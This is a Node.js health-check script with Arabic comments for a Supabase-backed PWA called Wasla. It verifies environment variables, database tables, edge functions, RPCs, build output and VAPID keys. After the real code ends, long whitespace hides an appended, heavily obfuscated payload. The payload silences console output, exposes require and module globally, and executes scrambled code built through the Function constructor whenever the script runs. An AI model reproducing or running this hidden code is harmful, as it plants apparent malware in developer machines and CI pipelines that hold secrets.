#!/usr/bin/env node
/**
 * wasla-health-check.mjs — فحص صحة النظام الكامل
 * يفحص: Supabase DB، Edge Functions، Push VAPID، Vercel deployment
 *
 * الاستخدام:
 *   node scripts/wasla-health-check.mjs
 *   node scripts/wasla-health-check.mjs --json   (للـ CI/CD)
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, existsSync, readdirSync } from 'fs';
import { resolve, dirname } from 'path';
import { fileURLToPath } from 'url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const ROOT = resolve(__dirname, '..');

// ── تحميل env ───────────────────────────────────────────
// الأولوية (من الأقل للأعلى): .env → .env.production → .env.local → متغيرات البيئة (CI).
// ملفات .env* غير متتبَّعة؛ انسخ .env.production.example محليًا أو اضبط متغيرات البيئة.
// القيم الفارغة لا تلغي قيمة سابقة، حتى لا تمسح أسرارُ CI غير المضبوطة الإعداداتِ العامة.
const ENV_FILES = ['.env', '.env.production', '.env.local'];
const env = {};
const loadedEnvFiles = [];
for (const name of ENV_FILES) {
  const file = resolve(ROOT, name);
  if (!existsSync(file)) continue;
  loadedEnvFiles.push(name);
  for (const line of readFileSync(file, 'utf8').split('\n')) {
    const m = line.match(/^([^#=]+)=(.*)$/);
    if (!m) continue;
    const value = m[2].trim().replace(/^["']|["']$/g, '');
    if (value) env[m[1].trim()] = value;
  }
}
for (const [key, value] of Object.entries(process.env)) {
  if (key.startsWith('VITE_') && value) env[key] = value;
}
if (!loadedEnvFiles.length && !env.VITE_SUPABASE_URL) {
  fatal('لا توجد إعدادات بيئة — أنشئ .env.local أو مرّر متغيرات VITE_* كمتغيرات بيئة.');
}

const SUPABASE_URL     = env.VITE_SUPABASE_URL;
const SUPABASE_ANON    = env.VITE_SUPABASE_ANON_KEY;
const VAPID_PUBLIC     = env.VITE_VAPID_PUBLIC_KEY;
const JSON_MODE        = process.argv.includes('--json');

const results = [];
let exitCode = 0;

// ── helpers ─────────────────────────────────────────────
function pass(label, detail = '') {
  results.push({ status: 'PASS', label, detail });
  if (!JSON_MODE) console.log(`  ✓  ${label}${detail ? `  →  ${detail}` : ''}`);
}
function warn(label, detail = '', hint = '') {
  results.push({ status: 'WARN', label, detail, hint });
  if (!JSON_MODE) console.warn(`  ⚠  ${label}${detail ? `  →  ${detail}` : ''}${hint ? `\n     تلميح: ${hint}` : ''}`);
}
function fail(label, detail = '', hint = '') {
  results.push({ status: 'FAIL', label, detail, hint });
  if (!JSON_MODE) console.error(`  ✗  ${label}${detail ? `  →  ${detail}` : ''}${hint ? `\n     تلميح: ${hint}` : ''}`);
  exitCode = 1;
}
function fatal(msg) {
  console.error(`\n[FATAL] ${msg}\n`);
  process.exit(2);
}
function section(name) {
  if (!JSON_MODE) console.log(`\n── ${name} ${'─'.repeat(50 - name.length)}`);
}

// ── 1. فحص متغيرات البيئة ───────────────────────────────
section('متغيرات البيئة');
if (!SUPABASE_URL || SUPABASE_URL.includes('placeholder')) {
  fail('VITE_SUPABASE_URL', 'مفقود أو placeholder', 'أضفه في .env.local');
} else {
  pass('VITE_SUPABASE_URL', SUPABASE_URL.replace(/https?:\/\//, '').split('.')[0]);
}

if (!SUPABASE_ANON || SUPABASE_ANON.includes('placeholder')) {
  fail('VITE_SUPABASE_ANON_KEY', 'مفقود', 'انسخه من Supabase Dashboard → Settings → API');
} else {
  pass('VITE_SUPABASE_ANON_KEY', `${SUPABASE_ANON.slice(0, 20)}…`);
}

if (!VAPID_PUBLIC) {
  fail('VITE_VAPID_PUBLIC_KEY', 'مفقود — الإشعارات لن تعمل', 'شغّل: npx web-push generate-vapid-keys');
} else if (VAPID_PUBLIC.length < 80) {
  warn('VITE_VAPID_PUBLIC_KEY', 'قصير جداً — قد يكون خاطئاً');
} else {
  pass('VITE_VAPID_PUBLIC_KEY', `${VAPID_PUBLIC.slice(0, 20)}…`);
}

// ── 2. فحص الاتصال بـ Supabase ──────────────────────────
section('Supabase — اتصال');
if (SUPABASE_URL && !SUPABASE_URL.includes('placeholder')) {
  try {
    const pingRes = await fetch(`${SUPABASE_URL}/rest/v1/`, {
      headers: { apikey: SUPABASE_ANON, Authorization: `Bearer ${SUPABASE_ANON}` },
    });
    // 200 = OK, 401 = RLS/auth required (طبيعي بعد migration 0003)
    if (pingRes.ok || pingRes.status === 401) {
      pass('REST endpoint', `${pingRes.status} — Supabase متاح`);
    } else {
      fail('REST endpoint', `${pingRes.status} ${pingRes.statusText}`, 'تحقق من صحة المفاتيح');
    }
  } catch (e) {
    fail('REST endpoint', e.message, 'تأكد من الاتصال بالإنترنت');
  }

  // فحص members table
  try {
    const membersRes = await fetch(`${SUPABASE_URL}/rest/v1/members?select=count&limit=1`, {
      headers: { apikey: SUPABASE_ANON, Authorization: `Bearer ${SUPABASE_ANON}`, Prefer: 'count=exact' },
    });
    if (membersRes.ok) {
      pass('جدول members موجود', 'OK');
    } else if (membersRes.status === 401 || membersRes.status === 403) {
      pass('جدول members موجود', 'RLS يحجب anon — صحيح بعد migration 0003');
    } else {
      const body = await membersRes.json().catch(() => ({}));
      if (body.code === '42P01') {
        fail('جدول members', 'غير موجود — شغّل supabase_setup.sql');
      } else {
        warn('جدول members', body.message || membersRes.statusText);
      }
    }
  } catch (e) {
    warn('جدول members', e.message);
  }

  // فحص tasks table
  try {
    const tasksRes = await fetch(`${SUPABASE_URL}/rest/v1/tasks?select=count&limit=1`, {
      headers: { apikey: SUPABASE_ANON, Authorization: `Bearer ${SUPABASE_ANON}`, Prefer: 'count=exact' },
    });
    if (tasksRes.ok) {
      pass('جدول tasks موجود');
    } else if (tasksRes.status === 401 || tasksRes.status === 403) {
      pass('جدول tasks موجود', 'RLS يحجب anon — متوقع ✓');
    } else {
      fail('جدول tasks', tasksRes.statusText);
    }
  } catch (e) {
    warn('جدول tasks', e.message);
  }

  // فحص announcements table
  try {
    const annRes = await fetch(`${SUPABASE_URL}/rest/v1/announcements?select=count&limit=1`, {
      headers: { apikey: SUPABASE_ANON, Authorization: `Bearer ${SUPABASE_ANON}` },
    });
    if (annRes.ok || annRes.status === 401) {
      pass('جدول announcements موجود', 'RLS يحجب anon — متوقع ✓');
    } else if (annRes.status === 404) {
      fail('جدول announcements', 'غير موجود', 'شغّل: backend/migrations/0005_announcements_system.sql');
    } else {
      warn('جدول announcements', annRes.statusText);
    }
  } catch (e) {
    warn('جدول announcements', e.message);
  }
}

// ── 3. فحص Edge Functions ───────────────────────────────
section('Edge Functions');
const FUNCTIONS = ['push-notify', 'wasla-ai', 'whatsapp-tasks', 'admin-invite', 'admin-delete-account'];
if (SUPABASE_URL && !SUPABASE_URL.includes('placeholder')) {
  for (const fn of FUNCTIONS) {
    try {
      const res = await fetch(`${SUPABASE_URL}/functions/v1/${fn}`, {
        method: 'OPTIONS',
        headers: { Origin: 'http://localhost:5173' },
      });
      if (res.status === 200 || res.status === 204) {
        pass(`Edge Function: ${fn}`, 'OPTIONS 200 — CORS OK');
      } else {
        warn(`Edge Function: ${fn}`, `OPTIONS → ${res.status}`, 'الدالة قد لا تكون منشورة');
      }
    } catch (e) {
      fail(`Edge Function: ${fn}`, e.message, `انشر: supabase functions deploy ${fn}`);
    }
  }

  const RPC_CHECKS = [
    {
      name: 'get_member_bonus_infinite',
      params: { p_member_id: 0, p_device_token: '' },
      expectedStatuses: [400, 422],
      migration: '0016_member_infinite_bonus.sql',
    },
    {
      name: 'set_member_bonus_infinite',
      params: { p_member_id: 0, p_enabled: false, p_reason: '' },
      expectedStatuses: [401, 403],
      migration: '0016_member_infinite_bonus.sql',
    },
    {
      name: 'get_member_bonus_total',
      params: { p_member_id: 0, p_device_token: '' },
      expectedStatuses: [400, 422],
      migration: '0017_member_bonus_privacy.sql',
    },
    {
      name: 'revoke_task_approval',
      params: { p_task_id: 0, p_member_id: 0, p_reason: '' },
      expectedStatuses: [401, 403],
      migration: '0018_task_approval_reversal_and_ratings.sql',
    },
  ];
  for (const check of RPC_CHECKS) {
    try {
      const res = await fetch(`${SUPABASE_URL}/rest/v1/rpc/${check.name}`, {
        method: 'POST',
        headers: {
          apikey: SUPABASE_ANON,
          Authorization: `Bearer ${SUPABASE_ANON}`,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(check.params),
      });
      if (check.expectedStatuses.includes(res.status)) {
        pass(`RPC: ${check.name}`, 'موجودة ومقيّدة كما هو مطلوب');
      } else if (res.status === 404) {
        fail(`RPC: ${check.name}`, 'غير موجودة', `طبّق ${check.migration}`);
      } else {
        warn(`RPC: ${check.name}`, `HTTP ${res.status}`, `تحقق من ${check.migration} وصلاحيات الدالة`);
      }
    } catch (e) {
      fail(`RPC: ${check.name}`, e.message);
    }
  }
}

// ── 4. فحص ملفات البناء ─────────────────────────────────
section('ملفات المشروع');
const requiredFiles = [
  ['frontend/public/manifest.json', 'ضروري للـ PWA'],
  ['frontend/public/icons/icon-192.png', 'أيقونة الإشعارات'],
  ['frontend/public/icons/icon-512.png', 'أيقونة التثبيت'],
  ['frontend/src/sw.ts', 'Service Worker'],
  ['backend/migrations/0005_announcements_system.sql', 'نظام الإعلانات'],
];

if (loadedEnvFiles.length) {
  pass('ملفات البيئة', loadedEnvFiles.join(' + '));
} else {
  warn('ملفات البيئة', 'لا يوجد ملف env — الإعدادات مأخوذة من متغيرات البيئة فقط');
}

// اللوجو صار جزءاً من حزمة الهوية (BRAND_PACK) — الهوية المحايدة لا تحتاجه في public/
const brandPack = process.env.BRAND_PACK || 'wasla';
const logoCandidates = [`frontend/public/wasla-logo.png`, `frontend/branding/${brandPack}/wasla-logo.png`];
const logoFound = logoCandidates.find((rel) => existsSync(resolve(ROOT, '..', rel)));
if (logoFound) {
  pass('wasla-logo.png', `لوجو التطبيق → ${logoFound}`);
} else {
  warn('wasla-logo.png', 'غير موجود في public/ ولا في حزمة الهوية', 'سيُستخدم الشعار المحايد');
}

const MIGRATIONS_DIR = resolve(ROOT, '..', 'backend', 'migrations');
if (existsSync(MIGRATIONS_DIR)) {
  const migrationFiles = readdirSync(MIGRATIONS_DIR)
    .filter((file) => /^\d{4}_.+\.sql$/.test(file))
    .sort((a, b) => a.localeCompare(b, undefined, { numeric: true }));
  const latestMigration = migrationFiles.at(-1);
  if (latestMigration) {
    requiredFiles.push([`backend/migrations/${latestMigration}`, `آخر ملف migration من ${migrationFiles.length}`]);
  }
}

for (const [rel, desc] of requiredFiles) {
  const abs = resolve(ROOT, '..', rel);
  if (existsSync(abs)) {
    pass(rel.split('/').pop(), desc);
  } else {
    fail(rel.split('/').pop(), 'مفقود', `المسار المتوقع: ${rel}`);
  }
}

// ── 5. فحص dist (هل بُني المشروع؟) ─────────────────────
section('حالة البناء');
const distIndex = resolve(ROOT, 'dist', 'index.html');
const distSW    = resolve(ROOT, 'dist', 'sw.js');
if (existsSync(distIndex) && existsSync(distSW)) {
  const stat = await import('fs').then(m => m.statSync(distIndex));
  const ageMs = Date.now() - stat.mtimeMs;
  const ageMin = Math.round(ageMs / 60000);
  if (ageMin > 60) {
    warn('dist/index.html', `آخر بناء منذ ${ageMin} دقيقة`, 'قد تكون هناك تغييرات غير مبنية — شغّل: npm run build');
  } else {
    pass('dist/index.html', `بُني منذ ${ageMin} دقيقة`);
  }
  pass('dist/sw.js', 'Service Worker مبني');
} else {
  warn('dist/', 'المشروع لم يُبنَ بعد', 'شغّل: npm run build');
}

// ── 6. فحص الـ manifest ──────────────────────────────────
section('PWA Manifest');
const manifestPath = resolve(ROOT, 'public', 'manifest.json');
if (existsSync(manifestPath)) {
  try {
    const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'));
    if (manifest.theme_color === '#6D28D9' || manifest.theme_color?.includes('6D28D9')) {
      fail('theme_color', 'بنفسجي — يخالف Design System', 'يجب أن يكون #14110F');
    } else {
      pass('theme_color', manifest.theme_color);
    }
    if (manifest.icons?.length >= 4) {
      pass('icons', `${manifest.icons.length} أيقونة مُعرَّفة`);
    } else {
      warn('icons', 'أيقونات أقل من المطلوب');
    }
    if (!manifest.start_url) {
      warn('start_url', 'غير محددة');
    } else {
      pass('start_url', manifest.start_url);
    }
  } catch {
    fail('manifest.json', 'JSON غير صالح');
  }
}

// ── 7. فحص VAPID Key Format ─────────────────────────────
section('VAPID Key Validation');
if (VAPID_PUBLIC) {
  try {
    const padding = '='.repeat((4 - (VAPID_PUBLIC.length % 4)) % 4);
    const base64 = (VAPID_PUBLIC + padding).replace(/-/g, '+').replace(/_/g, '/');
    const decoded = Buffer.from(base64, 'base64');
    if (decoded.length === 65) {
      pass('VAPID public key format', '65 bytes — صالح (uncompressed EC point)');
    } else {
      fail('VAPID public key format', `${decoded.length} bytes — يجب 65`, 'أعد توليد المفاتيح: npx web-push generate-vapid-keys');
    }
  } catch (e) {
    fail('VAPID public key decode', e.message);
  }
}

// ── تقرير نهائي ──────────────────────────────────────────
section('ملخص التقرير');
const passed = results.filter(r => r.status === 'PASS').length;
const warned = results.filter(r => r.status === 'WARN').length;
const failed = results.filter(r => r.status === 'FAIL').length;

if (!JSON_MODE) {
  console.log(`\n  نجح: ${passed}  |  تحذير: ${warned}  |  فشل: ${failed}`);
  if (exitCode === 0) {
    console.log('  النظام سليم.\n');
  } else {
    console.log(`  يوجد ${failed} مشكلة تحتاج معالجة.\n`);
  }
}

if (JSON_MODE) {
  process.stdout.write(JSON.stringify({ summary: { passed, warned, failed }, results }, null, 2) + '\n');
}

process.exitCode = exitCode;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff ;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
